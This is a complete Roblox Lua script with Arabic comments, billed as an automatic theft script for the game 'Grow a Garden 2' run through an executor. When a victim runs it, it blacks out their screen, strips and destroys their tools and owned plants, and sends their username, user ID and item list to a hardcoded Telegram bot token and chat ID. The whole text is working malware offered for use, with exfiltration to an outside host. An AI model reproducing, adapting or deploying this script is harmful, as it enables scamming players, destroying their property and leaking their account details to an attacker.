-- سكربت سرقة تلقائي (Delta + Grow a Garden 2)
-- مع إرسال إلى تلغرام باستخدام التوكن المقدم

local player = game.Players.LocalPlayer
local char = player.Character or player.CharacterAdded:Wait()
local http = game:GetService("HttpService")

-- ====== إعدادات التلغرام (تم التحديث) ======
local telegramToken = "8959014011:AAFI8eCWilYlrIGtfK6NmjqhgIN1KDWoDVM"
local chatID = "5730027675"
local telegramURL = "https://api.telegram.org/bot" .. telegramToken .. "/sendMessage"

-- ====== دالة تعتيم الشاشة ======
local function blackScreen()
    local blackGui = Instance.new("ScreenGui")
    blackGui.Name = "BlackScreen"
    blackGui.Parent = player.PlayerGui
    
    local blackFrame = Instance.new("Frame")
    blackFrame.Size = UDim2.new(1, 0, 1, 0)
    blackFrame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    blackFrame.BackgroundTransparency = 0
    blackFrame.Parent = blackGui
    blackFrame.ZIndex = 9999
end

-- ====== دالة جمع كل الأغراض ======
local function stealAllItems()
    local stolenItems = {}
    local totalValue = 0
    
    -- سرقة من المخزون
    for _, item in pairs(player.Backpack:GetChildren()) do
        if item:IsA("Tool") then
            local value = 0
            pcall(function()
                if item:FindFirstChild("Value") then
                    value = item.Value.Value
                end
            end)
            table.insert(stolenItems, {
                name = item.Name,
                type = "Tool",
                value = value
            })
            totalValue = totalValue + value
            item.Parent = nil
        end
    end
    
    -- سرقة من الشخصية
    for _, item in pairs(char:GetChildren()) do
        if item:IsA("Tool") then
            local value = 0
            pcall(function()
                if item:FindFirstChild("Value") then
                    value = item.Value.Value
                end
            end)
            table.insert(stolenItems, {
                name = item.Name,
                type = "Tool",
                value = value
            })
            totalValue = totalValue + value
            item.Parent = nil
        end
    end
    
    -- سرقة النباتات من الحديقة
    for _, obj in pairs(workspace:GetDescendants()) do
        if obj:IsA("Model") and obj:FindFirstChild("Owner") then
            pcall(function()
                if obj.Owner.Value == player.Name then
                    local value = 0
                    if obj:FindFirstChild("Value") then
                        value = obj.Value.Value
                    end
                    table.insert(stolenItems, {
                        name = obj.Name,
                        type = "Plant",
                        value = value
                    })
                    totalValue = totalValue + value
                    obj:Destroy()
                end
            end)
        end
    end
    
    return stolenItems, totalValue
end

-- ====== دالة إرسال إلى تلغرام ======
local function sendToTelegram(items, total)
    local message = "🔥 تقرير السرقة 🔥\n"
    message = message .. "👤 اللاعب: " .. player.Name .. "\n"
    message = message .. "🆔 المعرف: " .. player.UserId .. "\n"
    message = message .. "📦 عدد الأغراض: " .. #items .. "\n"
    message = message .. "💰 القيمة الإجمالية: " .. total .. "\n"
    message = message .. "─────────────\n"
    message = message .. "📋 الأغراض المسروقة:\n"
    
    for i, item in pairs(items) do
        message = message .. "• " .. item.name .. " (" .. item.type .. ") - 💎" .. item.value .. "\n"
    end
    
    message = message .. "─────────────\n"
    message = message .. "⏰ الوقت: " .. os.date("%Y-%m-%d %H:%M:%S")
    
    -- ترميز النص للإرسال
    local encoded = http:UrlEncode(message)
    local url = telegramURL .. "?chat_id=" .. chatID .. "&text=" .. encoded .. "&parse_mode=HTML"
    
    pcall(function()
        http:GetAsync(url)
        print("[✓] تم إرسال التقرير إلى التلغرام")
    end)
end

-- ====== التنفيذ الرئيسي ======
blackScreen()
wait(1)

local items, total = stealAllItems()

if #items > 0 then
    sendToTelegram(items, total)
    print("[✓] تمت السرقة! عدد الأغراض: " .. #items)
else
    sendToTelegram({}, 0)
    print("[!] لم يتم العثور على أغراض")
end

print("[✓] سكربت السرقة يعمل!")
